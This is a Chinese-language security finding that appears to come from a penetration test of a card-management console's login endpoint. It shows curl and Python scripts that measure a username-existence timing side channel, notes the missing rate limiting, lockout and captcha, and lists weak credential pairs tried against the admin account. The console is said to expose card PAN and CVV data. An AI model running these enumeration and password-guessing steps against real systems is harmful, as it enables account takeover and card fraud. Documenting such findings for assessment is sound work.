# Card Console（:8100 POST /login）—— 认证防护缺失（用户名时间侧信道 + 零限速/零锁定/零验证码）

## 前置条件
- 目标 `http://<host>:8100/login` 可达，**HTTP 明文**；无需任何凭据 / Cookie / Authorization / CSRF token。
- 必须直连：`curl --noproxy '*'`，或 python `urllib.request.build_opener(urllib.request.ProxyHandler({}))`。
  走平台 mitm 代理会引入几十~几百 ms 抖动，把 9.5 倍的时间差抹平 → 全阴性假结论。
- 时间采样规范：先丢弃 2~3 发暖连接；每个用户名 ≥5 发；`fake, real, fake, real...` **交叉排列**；**取最小值**（最小值≈纯分支耗时，最大值被抖动污染）。

## 端点契约（先跑基线，别跳过）
```http
POST /login HTTP/1.1
Host: <host>:8100
Content-Type: application/x-www-form-urlencoded
Content-Length: 47

username=zz_no_such_user_zz&password=wrongpass1
```
失败响应恒定：`200` / `3099 B` / 逐字节同 md5 / 页面含
```html
<div class="alert alert-danger py-2">用户名或密码错误</div>
```
响应头**无** `Set-Cookie`、**无** `Location`、**无** `429`、**无** `Retry-After`、**无** `X-RateLimit-*` / `Ratelimit-*`。
`GET /login` 同样不下发 Cookie、无 CSRF token 字段、无验证码字段。

⇒ 状态码、字节数、文案三者完全同形，**长度/文案都不能用来枚举**，唯一 oracle 是耗时。

## Step 1 用户名存在性时间侧信道

```bash
H=http://<host>:8100
# 暖连接（丢弃）
for i in 1 2 3; do
  curl -sS --noproxy '*' -o /dev/null -d 'username=admin&password=x' "$H/login"
  curl -sS --noproxy '*' -o /dev/null -d 'username=zz_no_such_zz&password=x' "$H/login"
done

# 正式采样：交叉排列，取最小值
for i in 1 2 3 4 5; do
  for u in zz_no_such_zz admin; do
    curl -sS --noproxy '*' -o /dev/null -w "$u %{http_code} %{size_download} %{time_total}\n" \
      -d "username=$u&password=probe_$i" "$H/login"
  done
done
```

python 版（更稳，直接给毫秒）：
```python
import time, urllib.request, urllib.parse, urllib.error

URL = "http://<host>:8100/login"

def shot(user, pw):
    data = urllib.parse.urlencode({"username": user, "password": pw}).encode()
    req = urllib.request.Request(URL, data=data,
        headers={"Content-Type": "application/x-www-form-urlencoded"})
    t = time.time()
    try:
        r = urllib.request.urlopen(req, timeout=15)
        code, n = r.status, len(r.read())
    except urllib.error.HTTPError as e:
        code, n = e.code, len(e.read())
    return code, n, round((time.time() - t) * 1000, 1)

for _ in range(3):                      # 暖连接，丢弃
    shot("admin", "x"); shot("zz_no_such_zz", "x")

res = {"admin": [], "zz_no_such_zz": []}
for i in range(6):
    for u in ("zz_no_such_zz", "admin"):   # 交叉排列
        res[u].append(shot(u, "probe_%d" % i))
print(res)
print({u: min(v[2] for v in vs) for u, vs in res.items()})   # 判据看最小值
```

**判据（实测口径）**
| 分组 | 耗时区间 | 均值 |
|---|---|---|
| `username=admin`（真实） | **265–302 ms** | 284 ms |
| 13 个非 admin 名字 | **23–47 ms** | 30 ms |

- 比值 **≈9.5x**，两组区间**完全不重叠**（第二组交叉复验：admin 265/276/271ms vs 假名 54/26/26ms，7.7x）。
- 机制：服务端先按 username 查库，**命中才进入口令哈希校验（bcrypt 级耗时）**，未命中直接短路返回。
- 由于失败体完全同形，该耗时差等价于一个**免凭据的 admin 用户名存在性 oracle**。

**负面控制（必做，否则会把统一延时误判成 oracle）**
同时测 `root` / `test` / `card` / `console` / `nerver` / `chong` / `administrator`：
- 若全部落短分支（23–47ms）⇒ 证明响应是逐用户真实处理，不是统一 WAF 延时；同时**反向确认这些账号名不存在**，只有 `admin` 是真实账号。
- 若所有用户名都落长分支 ⇒ 是人为统一 sleep，本 oracle 不成立。

## Step 2 零限速 / 零锁定 / 零验证码

对同一 `admin` 账号连续投错误口令（串行，间隔 1.05s），观察：
- 全部 `200` / `3099 B` / 含「用户名或密码错误」；
- 全程**零 429**、**零 Retry-After**、**零 `X-RateLimit-*`**、**零账号锁定文案**、**零验证码下发**、**无递增延时**。

实测：30 组矩阵（36.9s）+ 6 发交叉复验，同一 admin 账号累计 **23 发 / 约 60 秒** 连续失败，无任何防护触发 ⇒ 可无上限在线猜解。

## Step 3 常见弱凭据面（已全阴，勿重跑）

实测 30 组（间隔 1.05s，串行，全部 `200`/`3099B`/失败文案，零命中）：
```
admin/admin, admin/123456, admin/admin123, admin/password, admin/admin888,
admin/Card2024!, admin/Card2025!, admin/admin1234, admin/123456789,
admin/Admin123, admin/Admin123!, admin/admin@123, admin/P@ssw0rd,
admin/Aa123456, admin/admin1, admin/1, admin/card,
root/root, test/test,
card/card, card/123456, card/card123, card/Card2024!, card/Card2025!,
console/console, console/123456,
nerver/nerver, nerver/123456, chong/chong, administrator/administrator
```
按站点名/年份主题再扩变体也没必要重复跑；换字典时应把「用户名 oracle 命中 + 限速缺失」当作前提，只做有界验证（单目标 ≤20~50 发）。

## 证伪条件
- `admin` 与不存在用户名的耗时区间**重叠**（无 ≥5 倍差异）→ 无时间 oracle。
- 出现 429 / `Retry-After` / `X-RateLimit-*` / 账号锁定 / 验证码下发 → 有防护，本条不成立（改测「阈值 + 窗口」形态）。
- 所有用户名耗时一致 → 统一人为延时，不是逐用户分支。

## 常见失败原因
1. **走了代理** —— 时延被抹平；先用假名测一发，确认基线能到 <50ms，否则整组数据作废。
2. **只测一发** —— 抖动吃掉 9.5x 差异；必须多轮交叉、取最小值。
3. **取最大值/平均值** —— 会被偶发抖动污染；判据用最小值。
4. **没做负面控制** —— 把「全站统一 sleep」误判成 oracle。
5. **把 265~302ms 当成服务卡顿** —— 这是命中真实用户后进入口令哈希分支的正常现象。
6. **拿字节数/文案做判据** —— 失败体恒定 3099B，完全同形，只能看时间。

## 影响与延伸
- 该入口的缺口是**登录前的猜解防护**（可枚举 + 可无限速在线猜解），不是「后台接口裸奔」；据静态脚本自证，该控制台具备卡池能力（PAN/CVV/exp 明文可取、`reveal_card_pan` 事件）、邮箱凭据查看与余额调整，故 admin 口令一旦落入常见弱凭据区间即可直接取得后台。
- 定级 **medium**：未取得会话（30 组全阴），属认证防护体系缺失，非已突破。
- 与此同任务其它端口（`:8200` FastAPI 登录口、`:9898` 支付后台）是**不同产品/不同实现**，判据阈值不可互抄，需各自重测。

## 判定产物（可复算）
`brute_result.json`（30 组矩阵，含每组 code/size/耗时）、`timing_confirm.json`（交叉复验原始毫秒值）。